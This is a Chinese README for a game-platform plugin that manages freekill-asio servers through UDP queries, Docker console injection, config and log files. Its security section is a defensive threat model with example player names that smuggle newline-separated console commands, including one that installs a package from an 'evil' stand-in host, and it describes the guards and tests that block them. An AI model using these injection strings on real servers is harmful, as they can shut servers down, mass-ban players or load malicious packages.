# plugin-freekill

GamePlatform 平台的 **FreeKill（新月杀）** 插件全栈实现。

新月杀是一款开源三国杀 / 「最适合 DIY 的桌游框架」（Qt + Lua 客户端 + C++17 `freekill-asio` 服务端）。
本插件面向 **[freekill-asio](https://github.com/Qsgs-Fans/freekill-asio)**（当前主流服务端）；
**不面向** `Qsgs-Fans/FreeKill` 内置的旧 Qt 服务端（官方已明确「仅单机局域网有限支持，不推荐」）。

- 游戏标识：`gameCode = freekill`，`pluginId = plugin-freekill`
- API 前缀：`/api/plugin/freekill/`
- 前端开发端口：**3103**

---

## 1. 通信路线（为什么是这四条）

调研结论：**「UDP 查询 + 控制台 stdin + 配置文件 + 日志文件」四件套，不做协议客户端，不自建 Lua 桥。**
依据见 `game_platform_manger/.scratch/plugin-research-2026-12/03-freekill.md` §3.1 通道对比表。

| 用途 | 通道 | 端口 | 依据 |
|---|---|---|---|
| 在线人数 / 容量 / 客户端版本要求 / 描述 / 图标 | **UDP `fkGetDetail`** | 9527/udp | `server_socket.cpp` `udpListener()`：官方内建、无鉴权、无副作用、成本≈0 |
| 踢人 / 封禁 / 广播 / 房间 / 拓展包 / 热重载 | **控制台 stdin** | — | `shell.cpp` 35 条命令，经宿主机 `script` + `docker attach` 注入容器主 pty；真机 E2E 已验证 |
| 服务器配置读写 | **文件** + `reloadconf` | — | `freekill.server.config.json`，热生效不用重启 |
| 日志 / 崩溃排查 | **文件** + 容器 stdout | — | `freekill.log`（30MB×5 滚动）；**段错误栈只在容器日志里** |

### 明确不采用的通道

| 通道 | 为什么不采用 |
|---|---|
| CBOR 客户端协议（9527/tcp） | 要模拟完整登录握手：semver 区间校验 + 拓展包 md5（`calcFileMD5` 无文档黑盒）+ 房间状态机。为了拉个房间列表维护一个游戏客户端，不划算。 |
| 内建 Admin HTTP `/api/lsroom`（9000） | 端口**硬编码不可配**、**无鉴权**、CORS 写死 `*`、仅 ≥0.1.16 存在、社区镜像根本没暴露。为了一个只读接口把玩家名单暴露到公网，不可接受。 |
| 直连 SQLite（users.db / packages.db） | 服务端对 `users.db` 有长事务（`transaction_mutex`），外部写入易 `SQLITE_BUSY`；更重要的是**内存缓存不会因外部写入刷新**，改包库还会绕过 `refreshMd5()` 导致客户端 md5 永久对不上。**只读可以考虑，写绝对不行。** |
| 自建 Lua 桥暴露 HTTP | 改 `packages/` 会触发 `refreshMd5` → 污染玩家侧包清单并踢人，且要跟着上游 Lua API 长期维护。 |

### 控制台下发的确切形式（真机 E2E 实测后修订）

服务端是容器主进程（`docker-entrypoint.sh → ./freekill-asio`），stdin/stdout 是容器主 pty（`/dev/pts/0`）。
**新起一个 `docker exec` 进程连不到正在运行的服务端 stdin**——在 exec 里再跑 `./freekill-asio`
只会起第二个服务端（或抢不到端口）。因此插件经宿主机命令通道执行：

```
script -q -c 'docker attach <容器名>' /dev/null
  ← pty 写入：printf '%s\n' '<命令>'
  ← 轮询输出，直到出现 "Running command:" 且末尾重新出现提示符 "fk-asio> "
  ← 发送 Ctrl-P Ctrl-Q（\020\021）让 docker attach 分离
```

- `<容器名>` 取实例 `configInfo.containerName` → `configInfo.CONTAINER_NAME`（部署变量）→ `runtimeMetadata.containerName` → 默认 `freekill`
- 命令/容器名/等待 tick 作为 `bash -c` 的**位置参数**传入，不拼进脚本正文；整体再经 POSIX 单引号转义（`'` → `'\''`）
- 完成信号是 **readline 重新打印 `fk-asio> ` 提示符**（`Shell::run()` 的命令处理是同步的，处理期间不会重绘提示符）
- **绝不能关闭 stdin 等 EOF**：EOF 会被 readline 当成 Ctrl-D，服务端会正常退出、容器被重启（真机踩过）
- 每次调用短暂 attach，按实例加锁串行，避免仪表盘/玩家/房间并发轮询抢同一个 pty
- 控制台输出全部由 spdlog 打在 **Shell 线程**上（`26-12-27 23:41:26.577 Shell[I] ...`），`clean()` 剥前缀保留消息体；
  其它线程（`RoomThread`/`MainThread`）日志与 readline 回显（命令原文、提示符、`Running command:`）被丢弃
- 空结果有显式文案：`No online player.` / `No running room.`，解析为「已知为空」而不是「未知」
- 玩家 `state` 是 `getStateString()` 字符串（online/trust/run/leave/robot/offline/invalid），不是数字状态码
- 拓展包 `install`/`upgrade`/`syncpkgs` 走同一条主机命令通道，只是等待 tick 更长（默认 30s / 长命令 300s），
  不会被宿主 compose 适配器内嵌的 **60s** 超时打断

---

## 2. 功能清单

| 菜单（契约 §2.2） | 路径 | 后端接口 | 能力 |
|---|---|---|---|
| 概览（1） | `/dashboard` | `GET /instances/{id}/dashboard` | 运行状态、在线/容量（UDP）、客户端版本要求、控制台通道自检、在线玩家、房间 |
| 控制台（10） | `/console` | `POST /instances/{id}/console`、`GET .../history`、`GET .../test` | 命令执行 + 历史 + 通道自检 |
| 玩家管理（20） | `/players` | `GET .../players`、`POST .../players/{kick,ban,unban,tempban,banip,resetpassword,broadcast}` | 在线列表（双格式）、踢/封/解封/临时封/封IP/重置密码/广播、玩家档案 |
| 房间（30） | `/rooms` | `GET .../rooms`、`POST .../rooms/{kill,broadcast}` | 房间列表（双格式）、解散房间、房间内广播、`stat` |
| 拓展包（40） | `/packages` | `GET .../packages`、`POST .../packages/{install,enable,disable,upgrade,remove,sync,reloadconf}` | 列表、增删启停升级、同步包清单、热重载 |
| 服务器配置（50） | `/settings` | `GET/POST .../settings`、`GET .../settings/status` | 读写 `freekill.server.config.json` + 热重载、UDP 排障探测 |
| 日志（60） | `/logs` | `GET .../logs`、`.../container`、`.../files`、`.../events` | 应用日志、容器日志（崩溃栈）、文件清单、结构化事件 |

另有两个辅助接口：`GET /info`（插件元数据 + 提示文案）、`GET /udp/probe?host=&port=`（直连 UDP 排障）。

### `InstanceInfoProvider`（ADR-0017）

在线人数与容量走 UDP。**失败返回 `null` 表示「本次不可知」**，主应用用库中存量值兜底、不落库——
**绝不返回 0**：0 和「查不到」在运维上是完全不同的信号。

---

## 3. 安全：命令注入防护（最高优先级）

### 威胁模型

FreeKill 的玩家名由**玩家自己注册**，而服务端 `src/server/admin/shell.cpp` 把
`kick`/`ban`/`msg` 的参数**原样拼进命令，没有任何转义**。所以：

```
注册名 = "x\nquit"                      → 服务器直接关服
注册名 = "x\nban 所有正常玩家名"        → 批量封号
注册名 = "x\ninstall http://evil/pkg"   → 装恶意拓展包
```

这不是理论风险——这是「普通玩家注册一个名字就能关掉你的服务器」。

### 四道防线

| 层 | 机制 | 位置 |
|---|---|---|
| 1 | **白名单校验** `^[\w\u4e00-\u9fa5-]{1,32}$`。换行/空格/引号/分号/反引号/`$`/`\|`/`&` 全部在字符集外，**结构上不可能**注入 | `FkCommandGuard.requireIdentifier` |
| 2 | **显式控制字符/换行拒绝**（可诊断的错误信息；防止将来放宽白名单时把口子一起打开） | 同上 |
| 3 | **广播文本剔除** `\r\n` 与全部控制字符、压缩空白、限 200 字（换行是唯一能造出新命令的字符） | `FkCommandGuard.requireBroadcastText` |
| 4 | **命令动词白名单**：即使前端认证被绕过，也只能下发管理动词。**不含 `quit` / `crash`**——关服走平台实例生命周期 | `FkCommandGuard.isAllowedConsoleCommand` |

补充：`FkConsoleService.shellQuote` 做 POSIX 单引号转义（第二道 shell 层防御）；
`exec()` 里再断言一次「无换行」。

### 证明方式

- `FkCommandGuardTest`（**87 个用例**）逐条断言含 `\n` / `\r` / `\r\n` / `\0` / U+2028 / `;` / `|` / 反引号 / `$()` 的名字被拒，
  同时断言合法名字**不被误伤**（防过度防护）
- `FkConsoleServiceTest` 用假 `InstanceQueryService` **捕获真正下发给宿主的命令**：
  含换行的名字被拒后，`instanceQuery.executed` **为空**——证明它根本没机会到达 stdin
- `quit` / `crash` 在下发前被拒，同样 `executed` 为空

---

## 4. 输出格式漂移（风险 R1）

`lsroom` / `lsplayer` 的输出格式在版本间变过，**社区面板在新版服务端上已经失效**（会显示 0 而不是报错）。

| 命令 | 老版 | 新版（master） |
|---|---|---|
| `lsplayer` | `1 , "玩家名"` | `玩家名 {id:12, connId:34, state:2}` |
| `lsroom` | `1 , "房间名"` | `1, 房间名 {mode:1, running=1, pw:0}` |

本插件**两种都认**，并且：

- **解析失败返回 `unknown=true`，不返回 0** —— 「0 个在线玩家」和「解析不出来」必须能被区分
- `null` 输出（通道失败）≠ 空串（命令跑了、真的没人）、`""` 才算「真的空」
- 用 spdlog 日志行正则 + 启动横幅白名单过滤混流噪声
- 剥 ANSI 之后再匹配（`AnsiStripper` 覆盖 CSI / OSC / DCS / 8-bit C1 / readline bracketed-paste 标记）

`FKConsoleParserTest` 对**两种格式、混合格式、带 ANSI、带日志混流、缺字段、未知格式**都有用例。

---

## 5. UDP `fkGetDetail` 的数组容错

```
[0] 最低客户端版本  [1] 图标 URL  [2] 描述  [3] 容量  [4] 在线人数  [5] 回显
```

这是**位置敏感、无字段名的裸数组**——上游在中间插一个字段，后面全部错位，界面上就会出现
「在线 890 人 / 容量 12」这种荒唐数字。`FkDetailParser` 的策略：

1. **只取前 5 个**（第 6 个回显忽略，更多字段忽略）
2. 少于 3 个元素 → `available=false`（不可信）
3. 元素 4 不是数字 → 在线人数置 `null` 并给出「可能错位」warning，**不猜、不返回 0**
4. 从不抛异常：非 JSON / 空包 / 乱码一律降级

`FkDetailParserTest`（**23 个用例**）覆盖 0/1/2/3/4/5/6/7 元素、错位、负数、小数、字符串数字、`null` 字段、非 JSON。

---

## 6. 部署

`getDeployConfigs()` 只声明 `docker-compose`。模板的三个**硬性要求**（少一个就有一半功能不可用）：

| 要求 | 缺了会怎样 |
|---|---|
| `tty: true` + `stdin_open: true` | 控制台是 GNU readline 阻塞读 stdin。容器不给 TTY/stdin，**踢人/封禁/广播/房间列表/拓展包管理全部失效** |
| `"<端口>:9527"` **和** `"<端口>:9527/udp"` | 社区推荐 compose 只映射 TCP。UDP 缺失 → 在线人数**永远显示未知** |
| `workingDir: /app` | freekill-asio 的所有数据路径都是相对路径，**必须从工作目录运行** |

镜像默认 `firfe/freekill:0.1.14`（社区镜像，官方**没有** Docker 镜像——`distro/docker/Dockerfile` 只有一行「留作习题」）。
**必须钉死版本**：该仓库没有 `latest` 标签。

### 端口坑（R9）

`freekill-asio` 对 `-p` 的非法值（`<1024` 或 `>65535`）**不报错**，而是 `std::rand()` 随机选一个端口。
实例「起来了但谁也连不上，日志里还看不出原因」。部署向导的 `PORT` 变量已说明这一点，插件侧 `requirePort` 也会拦。

---

## 7. 构建与验证

前置：平台 SDK 已安装到本地仓库（`D:\dev\maven_repo`）。

```powershell
# 后端（含 UT）
mvn -B -o -f plugin-freekill/pom.xml test
# 实测：Tests run: 182, Failures: 0, Errors: 0, Skipped: 0

# 前端
cd plugin-freekill/frontend
npm install
npm run build     # 产物 dist/，打包时自动拷进 jar 的 ui/
```

打包（前端产物自动打入 jar 的 `ui/`）：

```powershell
cd plugin-freekill
mvn -B -o -DskipTests package
# 产物：plugin-freekill-core/target/plugin-freekill-core-1.0.0.jar
```

### 前端路由 ↔ 菜单对齐的强制门禁

`FreekillExtensionTest#frontendRoutesMatchMenus` **直接解析 `frontend/src/router/index.ts`**，
与 `getMenus()` 的 path 做集合比对。

**改前端路由而不同步改 Java，后端 UT 会直接失败**（已实测：把 `/rooms` 改成 `/roomz` → `BUILD FAILURE`）。
这是"菜单点击白屏"的唯一自动化防线。

前端尚未检出（只构建后端）时该用例会自动 skip，不阻断后端构建。

---

## 8. 已知限制

### 8.1 服务端 / 客户端版本强绑定（R6，最重要）

握手阶段 `AuthManager::checkVersion()` 用 **semver 区间硬校验**，不匹配直接下发
`server supports version %1, please update` 并断线。

> **升级服务端后，所有旧版客户端都连不上，玩家必须先升级客户端。**

前端在「概览」和「服务器配置」页显式提示，并展示 UDP 返回的最低客户端版本要求。
建议：升级前先广播通知 + 备份。

### 8.2 社区镜像滞后于上游（R7）

镜像停在 **0.1.14**（2026-07-05），上游已到 **0.1.17**（2026-08-30）。因此镜像版：

- **没有** 0.1.16+ 的内建 Admin HTTP API（本插件不用它，无影响）
- **没有**上游最新修复
- 仅支持 **amd64**

要跟上游请自建镜像（官方静态包仅 5.11 MB）：

```dockerfile
FROM debian:13-slim
RUN apt-get update && apt-get install -y lua5.4 ca-certificates && rm -rf /var/lib/apt/lists/*
COPY freekill-asio-static /app
WORKDIR /app
CMD ["./freekill-asio"]
```

然后把部署向导的 `IMAGE_REPO` / `IMAGE_TAG` 改成你的镜像。

### 8.3 拓展包操作会踢人（R8）

`install` / `remove` / `enable` / `disable` / `upgrade` / `syncpkgs` 都会让服务端重算拓展包清单 md5
（`refreshMd5()`）→ **所有「未开始」房间的玩家被立即踢出**，已开始房间收到 `#RoomOutdated` 飘字。

本插件的处理：

- 「拓展包」页顶部**常驻红色警示**，逐个说明影响范围 / 已开始房间的行为 / 原因 / 建议
- 每个写操作**二次确认**（`ElMessageBox`，确认按钮文案「我已知晓，继续执行」）
- **后端强制校验**请求体 `confirmKick=true`，否则 400——不只依赖前端弹窗
- 响应回传结构化 `refreshImpact`，前端不硬编码文案
- 官方必需包（`freekill-core`、`utility`）的「禁用/删除」按钮**禁用**，防误操作

`reloadconf` **不触发** `refreshMd5`，所以不会踢人（页面上单独标注）。

### 8.4 房间参数服务端不可控

房间由**客户端创建**：模式、人数上限、密码都在客户端「创建房间」界面设置。
服务端 `capacity` 是**全服总容量**，`roomCountPerThread` 是每个 Lua 线程承载的房间数。
**服务端没有单个房间的配置项**，插件只能看（`lsroom`）、解散（`killroom`）、房间内广播（`msgroom`）。

### 8.5 房间事件无日志

`freekill.log` **没有**房间创建/销毁、玩家进房退房的事件——想监控房间只能轮询 `lsroom`。
（登录/登出/重连/断线/临时封禁/启动/版本不匹配都有日志，见「日志 → 关键事件」页签）

### 8.6 控制台通道的真实形态与注意事项（真机 E2E 实测）

- 通道是 **`docker attach` 容器主 pty**（经宿主机 `script` 分配 pty），不是 `docker exec -i`；容器必须 `tty: true` + `stdin_open: true`
- freekill-asio 把 Shell 线程的输出全部用 spdlog 打印（线程名前缀 `Shell[I]`），**真实数据行带前缀**；
  `FkConsoleService.clean` 剥前缀保留消息体，`FkConsoleParser` 也能直接解析带前缀的原始文本
- 命令完成判定 = `Running command:` + 提示符 `fk-asio> ` 再次出现；每次调用约 0.6s，仪表盘（help + lsplayer + lsroom）约 2–4s
- **不能以 stdin EOF 结束 attach**：会被 readline 当 Ctrl-D → 服务端正常退出 → 容器重启；必须发 Ctrl-P Ctrl-Q 分离
- 如果宿主机没有 `script`（util-linux）命令，控制台会报明确错误；这是唯一的外部依赖
- 如果将来在裸机 + tmux 形态部署，需要另写一个 tmux `send-keys`/`capture-pane` 实现替换 `FkConsoleService.exec`

### 8.7 实测结论与仍未覆盖的项

已在 **firfe/freekill:0.1.14 容器镜像**（Docker Compose 部署、WSL2 主机）上验证：

1. UDP `fkGetDetail` 直连 `hostIp:9527/udp` 可达（在线人数 0 / 容量 100 / 最低客户端 0.5.19+）——
   **不要走 SSH 隧道**，`ssh -L` 只转发 TCP
2. `lsplayer` → `No online player.`、`lsroom` → `No running room.`、`pkgs` → 三列制表符（hash 前 8 位、启用 1/0）、
   `stat` → uptime / 在线数 / DB 内存、`help` → 完整命令帮助，均带 `Shell[I]` 前缀，解析正常
3. compose 必须同时映射 `PORT:9527` 与 `PORT:9527/udp`，并带 `tty: true` + `stdin_open: true`

仍未在真机验证：

1. 有真实玩家在线时的 `lsplayer` 行（`name {id:, connId:, state:online}`）与有房间时的 `lsroom` 行
   （`id, name {mode:, running=, pw:}`）——格式按 `shell.cpp` 源码实现，单测覆盖，但本次没有客户端连入
2. 0.1.16+/0.1.17 的 `tempmute` 参数（master 2 个 / 文档 3 个）→ **本插件仍不实现禁言**
3. 主机防火墙只放行 TCP 时的 UDP 可达性（会降级为「未知」；平台需能访问主机查询端口 UDP）
4. 裸机 + systemd 无 TTY 的部署形态（本插件面向 Docker Compose）

---

## 9. 目录结构

```
plugin-freekill/
├── pom.xml                          # 聚合 POM（parent = gpm-parent）
├── plugin-freekill-core/
│   ├── pom.xml
│   └── src/
│       ├── main/
│       │   ├── java/com/gameplatform/plugin/freekill/
│       │   │   ├── FreekillPlugin.java        # PF4J 入口（仅生命周期日志）
│       │   │   ├── FreekillExtension.java     # 扩展点：7 菜单 + compose 部署声明
│       │   │   ├── FreekillConstants.java
│       │   │   ├── controller/                # 6 个控制器，前缀 /api/plugin/freekill
│       │   │   ├── deploy/FreekillDeployConfig.java
│       │   │   ├── exception/FkExceptionHandler.java
│       │   │   ├── extension/FkPlayerProfile.java + spec/FkSpecs.java
│       │   │   ├── service/                   # 控制台/UDP/玩家/房间/拓展包/配置/日志/仪表盘
│       │   │   └── util/                      # AnsiStripper、FkCommandGuard
│       │   └── resources/plugin.properties
│       └── test/java/...                      # 182 个 UT
└── frontend/                                  # Wujie 子应用（Vue3 + Vite + Element Plus，端口 3103）
    └── src/
        ├── api/{request,index}.ts
        ├── composables/useInstance.ts
        ├── pages/{Dashboard,Console,Players,Rooms,Packages,Settings,Logs,NotFound}.vue
        ├── router/index.ts                    # 与 getMenus() 逐字对齐（UT 强制）
        ├── stores/plugin.ts
        ├── styles/{variables,index}.scss
        └── utils/{pluginSDK,runtime,wujiePopperFix}.ts
```

### 前端开发调试

```bash
cd frontend && npm run dev   # http://localhost:3103，/api 代理到主应用 8080
```

dev 模式无实例上下文，用 `?instanceId=<id>` 指定；wujie 模式由主应用注入 instanceId/token（hash 路由）。
